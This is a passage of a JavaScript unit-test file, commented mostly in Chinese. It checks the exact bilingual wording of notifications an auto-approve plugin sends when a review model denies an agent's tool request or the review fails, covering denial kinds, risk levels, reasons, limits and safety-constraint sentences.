  const authScoped = composeNotification({ kind: 'model-deny', language: 'zh', binding: BINDING, conclusion: { denialKind: 'other', risk: 'high', authorization: 'low', missingScope: '生产配置的写入', rationale: '未覆盖生产配置的写入' } });
  assert.doesNotMatch(authScoped, /现有授权没有覆盖生产配置的写入。/u, '旧 missingScope 不参与新模型拒绝通知');
  assert.match(authScoped, /审查模型的理由：未覆盖生产配置的写入/u);
  const authEn = composeNotification({ kind: 'model-deny', language: 'en', binding: BINDING, conclusion: { denialKind: 'other', risk: 'high', authorization: 'unknown', rationale: 'writes production configuration' } });
  assert.doesNotMatch(authEn, /Existing authorization does not cover/u);
  assert.doesNotMatch(authEn, /\(pwsh, requested workspace-write\)\.$/mu, '英文授权句不用工具名和档位代填范围');

  // 已禁止：denial_kind=prohibited 给完整安全段，并另给「不要请求用户批准／可以继续其他已获准的工作」；
  // 旧 prohibitedScope 与理由文本都不选禁止或安全句。
  const prohibitedZh = composeNotification({ kind: 'model-deny', language: 'zh', binding: BINDING, conclusion: { denialKind: 'prohibited', prohibitedScope: '删除发布目录' } });
  assert.match(prohibitedZh, /^\[自动审批\] 审查模型拒绝了 pwsh（请求 workspace-write）。/u, '禁止类首句用原稿模型拒绝句，不用审批卡句');
  assert.doesNotMatch(prohibitedZh, /用户已禁止或撤销/u, '旧 prohibitedScope 不再选句');
  assert.ok(prohibitedZh.includes(copyLine('6.4.6', '不能通过补授权解除的危险', 'zh', 0)), '禁止类给出不要请求批准句');
  assert.ok(prohibitedZh.includes(copyLine('6.4.6', '不能通过补授权解除的危险', 'zh', 1)), '禁止类给出可继续其他工作句');
  assert.ok(prohibitedZh.includes(RISK_MISSING.zh), '禁止类没有实报等级时写缺失句');
  // 禁止类与授权类一致：模型没有给理由时按原稿写「模型未提供判断理由。」，不静默省略。
  const missingReasonOf = (language) => copyLine('6.4.6', '模型没有给理由', language, 0);
  assert.ok(prohibitedZh.includes(`${HEAD_ZH}${missingReasonOf('zh')}`), '禁止类没有理由时写原稿缺失理由句');
  assert.ok(prohibitedZh.includes(SAFETY_CONDITION_ZH) && prohibitedZh.includes(SAFETY_CONSTRAINT_ZH), '禁止类附完整安全说明');
  assert.equal(prohibitedZh.split(SAFETY_CONSTRAINT_EN).length - 1, 1, '禁止类附指定英文原句一次');
  const prohibitedEn = composeNotification({ kind: 'model-deny', language: 'en', binding: BINDING, conclusion: { denialKind: 'prohibited' } });
  assert.match(prohibitedEn, /^\[auto-approve\] The review model denied pwsh \(requested workspace-write\)\./u, '英文禁止类首句用原稿模型拒绝句');
  assert.ok(prohibitedEn.includes(copyLine('6.4.6', '不能通过补授权解除的危险', 'en', 0)));
  assert.ok(prohibitedEn.includes(copyLine('6.4.6', '不能通过补授权解除的危险', 'en', 1)));
  assert.ok(prohibitedEn.includes(`${HEAD_EN}${missingReasonOf('en')}`), '英文禁止类没有理由时同样写原稿缺失理由句');
  assert.equal(prohibitedEn.split(SAFETY_CONSTRAINT_EN).length - 1, 1, '英文禁止类附指定英文原句一次');
  const prohibitedLevel = composeNotification({ kind: 'model-deny', language: 'zh', binding: BINDING, conclusion: { denialKind: 'prohibited', prohibitedScope: '删除发布目录', risk: 'high', rationale: '用户已禁止删除发布目录' } });
  assert.match(prohibitedLevel, /^\[自动审批\] 审查模型拒绝了 pwsh（请求 workspace-write）。/u);
  assert.ok(prohibitedLevel.includes(`${HEAD_ZH}${deniedLinesOf('zh')[2].replace('{risk}', RISK_WORD.zh.high)}`), '禁止类实报等级时给等级句');
  assert.ok(prohibitedLevel.indexOf('风险等级：') < prohibitedLevel.indexOf(copyLine('6.4.6', '不能通过补授权解除的危险', 'zh', 0)), '顺序：决定 → 理由 → 等级 → 禁止请示');
  assert.doesNotMatch(prohibitedLevel, /用户已禁止或撤销/u, '旧禁止范围句不出现');
  const textOnly = composeNotification({ kind: 'model-deny', language: 'zh', binding: BINDING, conclusion: { rationale: '用户已禁止删除发布目录' } });
  assert.doesNotMatch(textOnly, /用户已禁止或撤销/u, '不从理由文本猜“用户已禁止”');
  assert.doesNotMatch(textOnly, /不要请求用户批准这项危险操作/u, '理由文本也不触发禁止请示句');

  // 缺资料：说明还缺什么与可继续核对的位置（需求第 611 行），不写成动作危险或用户拒绝。
  // 缺资料只出现于复核故障，不用于模型拒绝通知；审查端口的结构化缺项与续核位置另见下方 §4.3 用例。
  const missingZh = composeNotification({ kind: 'failure', language: 'zh', binding: BINDING, failureCategory: 'review-failed', failureCode: 'recheck-incomplete', unverifiedFact: '该操作是否已获用户确认', continueFrom: '会话当前轮次', limit: null });
  assert.match(missingZh, /无法核实该操作是否已获用户确认，本次未自动允许。/u);
  assert.match(missingZh, /可从会话当前轮次继续核对。/u);
  const missingEn = composeNotification({ kind: 'failure', language: 'en', binding: BINDING, failureCategory: 'review-failed', failureCode: 'recheck-failed', unverifiedFact: 'whether the user approved this action', continueFrom: 'the current turn', limit: null });
  assert.match(missingEn, /Whether the user approved this action could not be verified\. This request was not automatically approved\./u);
  assert.match(missingEn, /You can continue checking the current turn\./u);

  // 普通故障：按失败码逐字选具体句，并说明本次已结束（需求第 615／616 行）。
  const ordinaryZh = composeNotification({ kind: 'failure', language: 'zh', binding: BINDING, failureCategory: 'review-failed', failureCode: 'model-call-failed', stage: 'reviewing', limit: null });
  assert.match(ordinaryZh, /模型审查未能完成：模型调用失败。本次申请已结束。/u);
  assert.match(ordinaryZh, /故障消除后可重新申请。/u);
  const ordinaryEn = composeNotification({ kind: 'failure', language: 'en', binding: BINDING, failureCategory: 'review-failed', failureCode: 'model-call-failed', stage: 'reviewing', limit: null });
  assert.match(ordinaryEn, /Model review could not finish: The model call failed\. This request has ended\./u);

  // 原因不明：不复用危险、授权或可恢复故障句。
  const unknownZh = composeNotification({ kind: 'failure', language: 'zh', binding: BINDING, failureCategory: 'unknown' });
  assert.match(unknownZh, /未取得可用的审查结论，原因未知。/u);
  assert.doesNotMatch(unknownZh, /故障消除后可重新申请|本次申请已结束/u, '原因不明不冒充可恢复或已解释');
  const unknownEn = composeNotification({ kind: 'failure', language: 'en', binding: BINDING, failureCategory: 'unknown' });
  assert.match(unknownEn, /No usable review decision was obtained\. The cause is unknown\./u);

  // 等级不参与分类：高风险配低授权或严重风险都不单独触发安全段；分类仍需 denial_kind 给出。
  const lowAuth = composeNotification({ kind: 'model-deny', language: 'zh', binding: BINDING, conclusion: { denialKind: 'other', risk: 'low', authorization: 'low', rationale: '授权等级低' } });
  assert.doesNotMatch(lowAuth, /现有授权没有覆盖/u, '低授权等级单独不推断为授权不足');
  assert.match(lowAuth, /审查模型的理由：授权等级低/u, '理由按需求 §6.4.6 第 721 行的理由句传达');
  assert.match(lowAuth, /风险等级：低。/u);
  assert.doesNotMatch(lowAuth, /模型未允许这项操作/, '不再复用审批卡的中立拒绝句（§6.4.6 第 721 行）');
  assert.doesNotMatch(lowAuth, literal(SAFETY_CONSTRAINT_ZH), 'other 分类不附安全说明');
  // 等级来源不可信（未提供或补写的旧值）不当作模型实报：不给等级句，按 §6.4.7 第 757 行写缺失句，不当作危险拒绝。
  const untrusted = composeNotification({ kind: 'model-deny', language: 'zh', binding: BINDING, conclusion: { risk: 'critical', riskSource: 'not-provided', rationale: '理由' } });
  assert.doesNotMatch(untrusted, /风险等级：/u, '来源不可信的等级不写进等级句');
  assert.ok(untrusted.includes(RISK_MISSING.zh), '来源不可信的等级按未提供处理');
  assert.doesNotMatch(untrusted, literal(SAFETY_CONSTRAINT_ZH), '未提供或补写的等级不当作模型实报危险');
});

test('需求 §6.4.6：未收完整按具体失败码选通知句，空响应与流故障仍用各自定稿句', async (t) => {
  const incompleteCases = [
    ['missing-finish', '未收到模型回复的结束标记。', 'No end marker was received for the model reply.'],
    ['data-after-finish', '模型回复结束后仍有额外数据。', 'Additional data arrived after the model reply ended.'],
    ['invalid-tool-arguments', '模型回复不含有效的审批结论。', 'The model reply contains no valid approval decision.'],
  ];
  for (const [code, zhReason, enReason] of incompleteCases) {
    const zh = composeNotification({ kind: 'failure', language: 'zh', binding: BINDING, failureCategory: 'review-failed', failureCode: code, stage: 'reviewing', limit: null });
    assert.ok(zh.includes(`模型审查未能完成：${zhReason}本次申请已结束。`), `${code}: ${zh}`);
    assert.equal(zh.includes('模型调用失败。'), false, `${code}: 不再回显不具体的调用失败句`);
    assert.equal(zh.includes('未能收全模型回复。'), false, `${code}: 记录理由不进通知`);
    const en = composeNotification({ kind: 'failure', language: 'en', binding: BINDING, failureCategory: 'review-failed', failureCode: code, stage: 'reviewing', limit: null });
    assert.ok(en.includes(`Model review could not finish: ${enReason} This request has ended.`), `${code}: ${en}`);
    assert.equal(en.includes('The model call failed.'), false, code);
    assert.equal(en.includes('The full model reply was not received.'), false, code);
  }
  // 可恢复的流故障给“模型调用失败。”，空响应给“模型没有给出结论。”。
  for (const code of ['stream-failure', 'model-call-failed']) {
    const zh = composeNotification({ kind: 'failure', language: 'zh', binding: BINDING, failureCategory: 'review-failed', failureCode: code, stage: 'reviewing', limit: null });
    assert.ok(zh.includes('模型审查未能完成：模型调用失败。本次申请已结束。'), `${code}: ${zh}`);
    const en = composeNotification({ kind: 'failure', language: 'en', binding: BINDING, failureCategory: 'review-failed', failureCode: code, stage: 'reviewing', limit: null });
    assert.ok(en.includes('Model review could not finish: The model call failed. This request has ended.'), `${code}: ${en}`);
  }
  const emptyZh = composeNotification({ kind: 'failure', language: 'zh', binding: BINDING, failureCategory: 'review-failed', failureCode: 'empty-response', stage: 'reviewing', limit: null });
  assert.ok(emptyZh.includes('模型审查未能完成：模型没有给出结论。本次申请已结束。'), emptyZh);
  assert.equal(emptyZh.includes('模型调用失败。'), false, '空响应不写成模型调用失败');
  const emptyEn = composeNotification({ kind: 'failure', language: 'en', binding: BINDING, failureCategory: 'review-failed', failureCode: 'empty-response', stage: 'reviewing', limit: null });
  assert.ok(emptyEn.includes('Model review could not finish: The model returned no decision. This request has ended.'), emptyEn);
  assert.equal(emptyEn.includes('The model call failed.'), false);
  const parseZh = composeNotification({ kind: 'failure', language: 'zh', binding: BINDING, failureCategory: 'format-invalid', failureCode: 'parse-invalid', stage: 'reviewing', limit: null });
  assert.ok(parseZh.includes('模型审查未能完成：模型回复不含有效的审批结论。本次申请已结束。'), parseZh);
  assert.equal(parseZh.includes('模型调用失败。'), false, '格式解析失败不写成调用失败');

  // 运行时把审查端口的失败码原样送到通知，记录仍保留“未能收全模型回复。”。
  for (const [code, zhReason] of [
    ['missing-finish', '未收到模型回复的结束标记。'],
    ['data-after-finish', '模型回复结束后仍有额外数据。'],
    ['invalid-tool-arguments', '模型回复不含有效的审批结论。'],
  ]) {
    const run = harness({
      records: true,
      config: { language: { agent: 'zh', ui: 'zh' } },
      review: async (binding, ctx) => {
        ctx.onStage('reviewing');
        return { kind: 'failure', failureCode: code, failureCategory: 'review-failed', stage: 'reviewing', reason: '未能收全模型回复。' };
      },
    });
    t.after(async () => { await run.runtime.stop(); run.cleanup(); });
    assert.equal(await run.request('s1', `c-${code}`), 'rejected');
    await run.runtime.idle();
    assert.ok(run.sent[0].text.includes(`模型审查未能完成：${zhReason}本次申请已结束。`), `${code}: ${run.sent[0].text}`);
    assert.equal(run.sent[0].text.includes('模型调用失败。'), false, code);
    const row = (await run.runtime.traceRecords('s1')).records[0];
    const detail = await run.runtime.traceRecord('s1', row.approvalId);
    assert.equal(detail.record.failureCode, code, `${code}: 记录保留同一失败码`);
    assert.match(detail.record.rationale, /未能收全模型回复。/u, `${code}: 记录理由沿用与通知不同的记录句`);
  }
});

test('既有理由带句号时不输出双句号（原稿理由行逐字取自需求 §6.4.6）', () => {
  const zhReasonPrefix = copyLine('6.4.6', '模型拒绝／模型给出的理由', 'zh', 1).replace('审查模型的理由：{reason}', '审查模型的理由：');
  const enReasonPrefix = copyLine('6.4.6', '模型拒绝／模型给出的理由', 'en', 1).replace('Reviewer’s reason: {reason}', 'Reviewer’s reason: ');
  const deniedZh = copyLine('6.4.6', '模型拒绝／模型给出的理由', 'zh', 0).replace('{action}', 'pwsh（请求 workspace-write）');
  const deniedEn = copyLine('6.4.6', '模型拒绝／模型给出的理由', 'en', 0).replace('{action}', 'pwsh (requested workspace-write)');
  // 理由以句号结尾时不再补一个句末句号（中文全角与英文半角各一例），理由原句逐字保留；实报等级按原稿列出。
  const zh = composeNotification({ kind: 'model-deny', language: 'zh', binding: BINDING, conclusion: { risk: 'low', authorization: 'low', rationale: '授权等级低。' } });
  assert.ok(zh.includes(deniedZh), zh);
  assert.ok(zh.includes(zhReasonPrefix + '授权等级低。'), zh);
  assert.ok(zh.includes(`风险等级：${RISK_WORD.zh.low}。`), zh);
  assert.doesNotMatch(zh, /。。/u);
  const en = composeNotification({ kind: 'model-deny', language: 'en', binding: BINDING, conclusion: { risk: 'low', authorization: 'low', rationale: 'Authorization is low.' } });
  assert.ok(en.includes(deniedEn), en);
  assert.ok(en.includes(enReasonPrefix + 'Authorization is low.'), en);
  assert.ok(en.includes(`Risk level: ${RISK_WORD.en.low}.`), en);
  assert.doesNotMatch(en, /\.\./u);
  // 理由不带句末标点：原文逐字保留、不改写标点；等级句与原稿一致。（占位符 {reason} 的句号随原表，不在此补二重标点。）
  const plain = composeNotification({ kind: 'model-deny', language: 'zh', binding: BINDING, conclusion: { risk: 'low', authorization: 'low', rationale: '授权等级低' } });
  assert.ok(plain.includes(zhReasonPrefix + '授权等级低'), plain);
  assert.ok(plain.includes(deniedZh));
  assert.ok(plain.includes(`风险等级：${RISK_WORD.zh.low}。`));
  assert.doesNotMatch(plain, /。。/u);
});

test('模型拒绝的旧辅助字段不选句、不触发安全段，理由与实报等级仍照实给出', () => {
  const zhScope = composeNotification({
    kind: 'model-deny',
    language: 'zh',
    binding: BINDING,
    conclusion: { denialKind: 'other', risk: 'high', authorization: 'low', missingScope: 'D:\\Q\\proj 的写入', rationale: '用户只准改一个文件' },
  });
  assert.doesNotMatch(zhScope, /现有授权没有覆盖/u, '旧 missingScope 不选授权句');
  assert.match(zhScope, /审查模型的理由：用户只准改一个文件/u);
  assert.match(zhScope, /风险等级：高。/u);
  assert.doesNotMatch(zhScope, /The agent must not attempt/u);
  assert.doesNotMatch(zhScope, /请用户确认这个范围|专项规则/u);
  assert.doesNotMatch(zhScope, literal(SAFETY_CONDITION_ZH), 'other 不附安全拒绝的适用条件');
  const enScope = composeNotification({
    kind: 'model-deny',
    language: 'en',
    binding: BINDING,
    conclusion: { denialKind: 'other', risk: 'high', authorization: 'low', missingScope: 'the project directory', rationale: 'User only allowed one file' },
  });
  assert.doesNotMatch(enScope, /Existing authorization does not cover/u, '英文同样不读旧 missingScope');
  assert.doesNotMatch(enScope, /The agent must not attempt/u);
  assert.doesNotMatch(enScope, literal(SAFETY_CONDITION_EN), '英文 other 不附适用条件');
  const zhFact = composeNotification({
    kind: 'model-deny',
    language: 'zh',
    binding: BINDING,
    conclusion: { denialKind: 'other', risk: 'medium', unverifiedFact: '该项操作是否属于本次任务', rationale: '无法确认' },
  });
  assert.doesNotMatch(zhFact, /无法核实该项操作是否属于本次任务/u, '旧 unverifiedFact 字符串不再选缺证句');
  assert.match(zhFact, /审查模型的理由：无法确认/u, '仍保留模型实际理由');
  assert.match(zhFact, /风险等级：中。/u);
  assert.doesNotMatch(zhFact, /请用户确认这个范围|专项规则|原因未知/u);
  const enFact = composeNotification({
    kind: 'model-deny',
    language: 'en',
    binding: BINDING,
    conclusion: { denialKind: 'other', risk: 'medium', unverifiedFact: 'whether this action belongs to the task', rationale: 'cannot confirm' },
  });
  assert.doesNotMatch(enFact, /Could not verify whether this action belongs to the task\. This request was not automatically approved\./u, '旧 unverifiedFact 不再选缺证句');
  assert.match(enFact, /Reviewer’s reason: cannot confirm/u);
  for (const language of ['zh', 'en']) {
    const noFact = composeNotification({ kind: 'model-deny', language, binding: BINDING, conclusion: { risk: 'medium', rationale: '原始理由' } });
    assert.match(noFact, /原始理由/u);
    assert.doesNotMatch(noFact, /无法核实|Could not verify|could not be verified/u);
  }
  assert.doesNotMatch(enFact, /ask the user to confirm its scope|special rule/iu);
  // 旧版字段 scope、prohibitedScope 不用于新模型拒绝的句子，也不从理由文本猜分类或安全段。
  const legacyField = composeNotification({
    kind: 'model-deny',
    language: 'zh',
    binding: BINDING,
    conclusion: { risk: 'high', authorization: 'low', scope: '旧版范围', prohibitedScope: '删除发布目录', rationale: '用户已禁止删除发布目录' },
  });
  assert.doesNotMatch(legacyField, /旧版范围/u);
  assert.doesNotMatch(legacyField, /用户已禁止或撤销/u);
  assert.doesNotMatch(legacyField, literal(SAFETY_CONDITION_ZH));
  assert.match(legacyField, /审查模型的理由：用户已禁止删除发布目录/u);
});

test('ISS-606：故障处逐字给出真实字段、当时上限（含单位）、用量、来源与下一步', () => {
  const fact = { category: 'review-timeout', field: 'reviewer.timeoutMs', adjustable: 'plugin', value: 180000, unit: 'ms', source: 'unknown', usage: 90000, usageUnit: 'ms', missing: [] };
  const zh = composeNotification({ kind: 'timeout', language: 'zh', binding: BINDING, failureCategory: 'review-timeout', stage: 'reviewing', limit: fact });
  assert.match(zh, /本次限制：reviewer\.timeoutMs/u);
  assert.match(zh, /当时生效的上限：180000 毫秒/u);
  assert.match(zh, /本次用量：90000 毫秒/u);
  assert.match(zh, /上限来源：来源未知。/u);
  assert.match(zh, /请先检查「reviewer\.timeoutMs」，再重新申请。/u);
  const en = composeNotification({ kind: 'timeout', language: 'en', binding: BINDING, failureCategory: 'review-timeout', stage: 'reviewing', limit: fact });
  assert.match(en, /Limit for this request: reviewer\.timeoutMs/u);
  assert.match(en, /Limit in effect: 180000 ms/u);
  assert.match(en, /Usage for this request: 90000 ms/u);
  assert.match(en, /Limit source: Unknown source\./u);
  assert.match(en, /Check "reviewer\.timeoutMs" before submitting a new request\./u);
});

test('ISS-606：取不到的上限／用量逐字写缺失句；模型服务侧限制只读不可调', () => {
  const missing = { category: 'review-failed', field: null, adjustable: 'none', value: null, unit: null, source: null, usage: null, usageUnit: null, missing: ['limit', 'usage'] };
  const zh = composeNotification({ kind: 'failure', language: 'zh', binding: BINDING, failureCategory: 'review-failed', failureCode: 'model-call-failed', limit: missing });
  assert.match(zh, /未记录当时的上限。/u);
  assert.match(zh, /本次用量未知。/u);
  assert.match(zh, /故障消除后可重新申请。/u);
  assert.doesNotMatch(zh, /本次限制：/u, '没有可定位字段时不编造字段');
  const service = { category: 'review-failed', field: null, adjustable: 'service', value: 4096, unit: 'tokens', source: null, usage: 1000, usageUnit: 'tokens', missing: [] };
  const zhService = composeNotification({ kind: 'failure', language: 'zh', binding: BINDING, failureCategory: 'review-failed', failureCode: 'window-cannot-fit', limit: service });
  assert.match(zhService, /当时生效的上限：4096 token/u);
  assert.match(zhService, /本次用量：1000 token/u);
  assert.match(zhService, /此限制由模型服务决定，不能在插件中修改。/u);
  assert.doesNotMatch(zhService, /上限来源|请先检查/u, '服务侧限制没有插件来源，也不诱导改插件设置');
  const enService = composeNotification({ kind: 'failure', language: 'en', binding: BINDING, failureCategory: 'review-failed', failureCode: 'window-cannot-fit', limit: service });
  assert.match(enService, /This model service sets this limit\. It cannot be changed in the plugin\./u);
});

test('ISS-608：运行时把模型结论的 denial_kind 交给通知，旧辅助字段不选句，记录保留真实等级', async (t) => {
  const risk = harness({ records: true, review: async () => ({ kind: 'model-deny', risk: 'critical', denialKind: 'unsafe', authorization: 'high', rationale: '会删除不可恢复的数据', riskSource: 'model', authorizationSource: 'model', rationaleSource: 'model', policy: { status: 'applied' } }) });
  t.after(async () => { await risk.runtime.stop(); risk.cleanup(); });
  assert.equal(await risk.request('s1', 'c-risk'), 'rejected');
  await risk.runtime.idle();
  assert.match(risk.sent[0].text, /^\[auto-approve\] The review model denied pwsh \(requested workspace-write\)\.$/mu);
  assert.match(risk.sent[0].text, /^\[auto-approve\] Reviewer’s reason: 会删除不可恢复的数据$/mu, '通知传达模型理由（ISS-656）');
  assert.match(risk.sent[0].text, /^\[auto-approve\] Risk level: Critical\.$/mu);
  assert.doesNotMatch(risk.sent[0].text, /^\[auto-approve\] Applicable policy: /mu, '加载了策略文件（policy.status=applied）不等于确定适用策略，不写策略句');
  assert.doesNotMatch(risk.sent[0].text, /bundled policy is unavailable/u, '已加载策略文件时也不写策略不可用句');
  assert.match(risk.sent[0].text, literal(SAFETY_CONDITION_EN), '实际安全拒绝附适用条件（本次通知语言的英文原文）');
  assert.ok(risk.sent[0].text.includes(SAFETY_CONDITION_EN), '英文通知给适用条件的英文原文');
  assert.equal(risk.sent[0].text.split(SAFETY_CONSTRAINT_EN).length - 1, 1, '英文安全原句逐字附一次');
  const riskRow = (await risk.runtime.traceRecords('s1')).records[0];
  assert.equal(riskRow.risk, 'critical');
  assert.equal(riskRow.riskSource, 'model');

  const auth = harness({ records: true, review: async () => ({ kind: 'model-deny', risk: 'high', denialKind: 'other', authorization: 'low', missingScope: '生产配置的写入', unverifiedFact: '该项操作是否属于本次任务', authorizedScope: '生产配置', rationale: 'writes production configuration', riskSource: 'model', authorizationSource: 'model' }) });
  t.after(async () => { await auth.runtime.stop(); auth.cleanup(); });
  assert.equal(await auth.request('s1', 'c-auth'), 'rejected');
  await auth.runtime.idle();
  assert.match(auth.sent[0].text, /^\[auto-approve\] Risk level: High\.$/mu, 'other 分类也有风险等级句');
  assert.doesNotMatch(auth.sent[0].text, /Existing authorization does not cover/u, '旧 missingScope 不再选授权句');
  assert.doesNotMatch(auth.sent[0].text, literal(SAFETY_CONDITION_EN), 'other 分类不附安全拒绝的适用条件');
  assert.doesNotMatch(auth.sent[0].text, literal(SAFETY_CONSTRAINT_EN), 'other 分类不附安全约束');
  assert.doesNotMatch(auth.sent[0].text, /^(?:\[自动审批\] |\[auto-approve\] )?Applicable policy: /mu, 'other 分类不写策略句');
  assert.doesNotMatch(auth.sent[0].text, /该项操作是否属于本次任务/u, '旧 unverifiedFact 字符串不进入通知');
  assert.equal((await auth.runtime.traceRecords('s1')).records[0].authorization, 'low');
  const authRow = (await auth.runtime.traceRecords('s1')).records[0];
  const authDetail = await auth.runtime.traceRecord('s1', authRow.approvalId);
  assert.equal(authDetail.record.missingScope, undefined, '旧 missingScope 不再写入记录');
  assert.equal(authDetail.record.unverifiedFact, undefined, '旧 unverifiedFact 字符串不再写入记录');

  const prohibited = harness({ records: true, review: async () => ({ kind: 'model-deny', risk: 'high', denialKind: 'prohibited', prohibitedScope: '删除发布目录', rationale: '用户已禁止删除发布目录', riskSource: 'model' }) });
  t.after(async () => { await prohibited.runtime.stop(); prohibited.cleanup(); });
  assert.equal(await prohibited.request('s1', 'c-prohibited'), 'rejected');
  await prohibited.runtime.idle();
  assert.match(prohibited.sent[0].text, literal(SAFETY_CONDITION_EN), '运行时传递 prohibited 分类并附适用条件');
  assert.ok(prohibited.sent[0].text.includes(copyLine('6.4.6', '不能通过补授权解除的危险', 'en', 0)), '运行时 prohibited 通知给出不要请求批准句');
  assert.ok(prohibited.sent[0].text.includes(copyLine('6.4.6', '不能通过补授权解除的危险', 'en', 1)));
  assert.doesNotMatch(prohibited.sent[0].text, /The user prohibited or withdrew permission for/u, '旧 prohibitedScope 不再选句');
  assert.equal(prohibited.sent[0].text.split(SAFETY_CONSTRAINT_EN).length - 1, 1);
});

test('需求 §6.4.6：语言快照为 zh/en 时模型拒绝通知逐字用 §6.4.6 原稿——等级、适用条件与安全约束；随包策略加载状态不决定策略句', async (t) => {
  // 运行时按审查结论的 policy.status=applied 把 policyLoaded=true 交给通知；中、英各一份。
  for (const language of ['zh', 'en']) {
    // 通知语言取请求进入时的 language.agent 快照：在 harness 的配置输入上设好。
    const env = harness({
      config: { language: { agent: language } },
      review: async () => ({ kind: 'model-deny', risk: 'critical', denialKind: 'unsafe', authorization: 'high', rationale: '会删除不可恢复的数据', riskSource: 'model', authorizationSource: 'model', rationaleSource: 'model', policy: { status: 'applied' } }),
    });
    t.after(async () => { await env.runtime.stop(); env.cleanup(); });
    assert.equal(await env.request('s1', `c-${language}`), 'rejected');
    await env.runtime.idle();
    const text = env.sent[0].text;
    const head = language === 'zh' ? HEAD_ZH : HEAD_EN;
    const verbatim = (part) => part.replace(/[.*+?^${}()|[\]\\]/gu, '\\$&');
    const row = copyRowOf('6.4.6', '模型拒绝／模型给出的理由');
    const denied = linesOf(row, language);
    assert.ok(denied[0].includes('{action}'), '原表第一句应有 {action} 占位符');
    assert.ok(denied[1].includes('{reason}'), '原表第二句应有 {reason} 占位符');
    assert.ok(denied[2].includes('{risk}'), '原表第三句应有 {risk} 占位符');
    assert.ok(denied[3].includes('{policy}'), '原表第四句应有 {policy} 占位符');
    assert.equal(denied.length, 4, '「模型拒绝／模型给出的理由／已知等级／适用策略」行应有四句');
    // 前三句（决定、理由、等级）逐字取自原表；第四句 `{policy}` 因无法确定具体策略不出现。
    const action = language === 'zh' ? 'pwsh（请求 workspace-write）' : 'pwsh (requested workspace-write)';
    const riskRowLine = deniedLinesOf(language)[2];
    assert.match(text, new RegExp(`^${verbatim(head)}${verbatim(denied[0]).replace(verbatim('{action}'), verbatim(action))}$`, 'mu'));
    assert.ok(text.includes(`${head}${denied[1].replace('{reason}', '会删除不可恢复的数据')}`), `${language}: 理由句逐字`);
    assert.ok(text.includes(`${head}${denied[2].replace('{risk}', RISK_WORD[language].critical)}`), `${language}: 等级句逐字（风险等级：/Risk level:）`);
    assert.ok(riskRowLine.includes('{risk}') && riskRowLine.includes('风险等级：') === (language === 'zh'), '等级句模板取自原稿');
    assert.doesNotMatch(text, /^\[(?:自动审批|auto-approve)\] (?:适用策略：|Applicable policy: |风险：|Risk: )/mu, '不写未经确定的策略句，也不用旧的「风险：」「Risk: 」');
    // 适用条件先于安全约束；中文另给中文说明，英文原句两语各一次。原稿第 4 句 `{policy}` 无法确定具体策略，
    // 整句不出现——断言的是原表该句的模板前缀本身不成句。
    assert.ok(denied[3].includes('{policy}'));
    assert.ok(!text.includes(`${head}${denied[3].split('{policy}')[0]}`), `${language}: 策略句整句不出现`);
    const conditionLine = conditionOf(language);
    assert.ok(text.includes(`${head}${conditionLine}`), `${language}: 适用条件用本次语言原文`);
    assert.ok(text.indexOf(conditionLine) < text.indexOf(SAFETY_CONSTRAINT_EN), `${language}: 适用条件先于英文安全原句`);
    assert.equal(text.split(SAFETY_CONSTRAINT_EN).length - 1, 1, `${language}: 指定英文原句只附一次`);
    const lineZh = language === 'zh' ? constraintZhOf() : constraintEnOf();
    if (language === 'zh') {
      assert.ok(text.includes(`${head}${SAFETY_CONSTRAINT_ZH}`), '中文通知给中文安全说明（§6.4.6 第 727 行原表左列）');
      assert.equal(SAFETY_CONSTRAINT_ZH, lineZh, '代码常量即原表中文安全列');
      assert.ok(text.indexOf(conditionLine) < text.indexOf(SAFETY_CONSTRAINT_ZH), '中文先适用条件后安全说明');
    } else {
      assert.ok(text.includes(SAFETY_CONSTRAINT_EN), '英文通知给原表右列英文原句');
      assert.equal(SAFETY_CONSTRAINT_EN, lineZh, '代码常量即原表英文安全列');
      assert.doesNotMatch(text, /不得用变通办法|用户同意只改变授权范围/u, '英文通知不夹中文说明');
    }
  }
});

test('需求 §6.4.6：安全拒绝但理由里已带指定英文原句——同一完整原句不再重复附一次；中文通知仍给条件与说明', () => {
  const zh = composeNotification({ kind: 'model-deny', language: 'zh', binding: BINDING, conclusion: { risk: 'critical', denialKind: 'unsafe', rationale: `删除不可恢复的数据。${SAFETY_CONSTRAINT_EN}`, policyLoaded: true } });
  assert.equal(zh.split(SAFETY_CONSTRAINT_EN).length - 1, 1, '指定英文原句在理由里已有，不再另附');
  assert.equal(SAFETY_CONSTRAINT_ZH, constraintZhOf());
  assert.ok(zh.includes(SAFETY_CONDITION_ZH) && zh.includes(SAFETY_CONSTRAINT_ZH), '中文适用条件与中文安全说明仍在');
  const en = composeNotification({ kind: 'model-deny', language: 'en', binding: BINDING, conclusion: { risk: 'critical', denialKind: 'unsafe', rationale: `Unrecoverable deletion. ${SAFETY_CONSTRAINT_EN}`, policyLoaded: true } });
  assert.equal(en.split(SAFETY_CONSTRAINT_EN).length - 1, 1, '英文理由已带同一完整原句，不重复');
  assert.ok(en.includes(SAFETY_CONDITION_EN), '适用条件仍在');
});

test('需求 §6.4.6：非安全拒绝即使加载了策略文件，也不写策略句、适用条件或安全约束；首句用模型拒绝原句，等级照实给', () => {
  const cases = [
    { label: 'other：仅缺授权', conclusion: { denialKind: 'other', risk: 'high', authorization: 'low', missingScope: '生产配置的写入', rationale: '未覆盖生产配置', policyLoaded: true } },
    { label: 'other：低授权实报', conclusion: { denialKind: 'other', risk: 'low', authorization: 'low', rationale: '授权等级低', policyLoaded: true } },
    { label: '无效分类按未分类', conclusion: { denialKind: 'risk', risk: 'critical', authorization: 'high', rationale: '会删除不可恢复的数据', policyLoaded: true } },
    { label: '没有理由', conclusion: { risk: 'low', policyLoaded: true } },
    { label: '旧 missingScope 不选句', conclusion: { denialKind: 'other', risk: 'high', authorization: 'low', missingScope: '生产配置的写入', rationale: '未覆盖生产配置', policyLoaded: true } },
    { label: '旧 prohibitedScope 不选句', conclusion: { denialKind: 'other', prohibitedScope: '删除发布目录', rationale: '用户已禁止删除发布目录', risk: 'high', policyLoaded: true } },
    { label: '旧 unverifiedFact 不选句', conclusion: { denialKind: 'other', risk: 'medium', unverifiedFact: '该项操作是否属于本次任务', rationale: '无法确认', policyLoaded: true } },
    { label: '没有实报等级', conclusion: { missingScope: '生产配置的写入', policyLoaded: true } },
  ];
  for (const language of ['zh', 'en']) {
    const head = language === 'zh' ? HEAD_ZH : HEAD_EN;
    const deniedRow = copyRowOf('6.4.6', '模型拒绝／模型给出的理由');
    const policyPrefix = /** @type {string} */ (linesOf(deniedRow, language, 3));
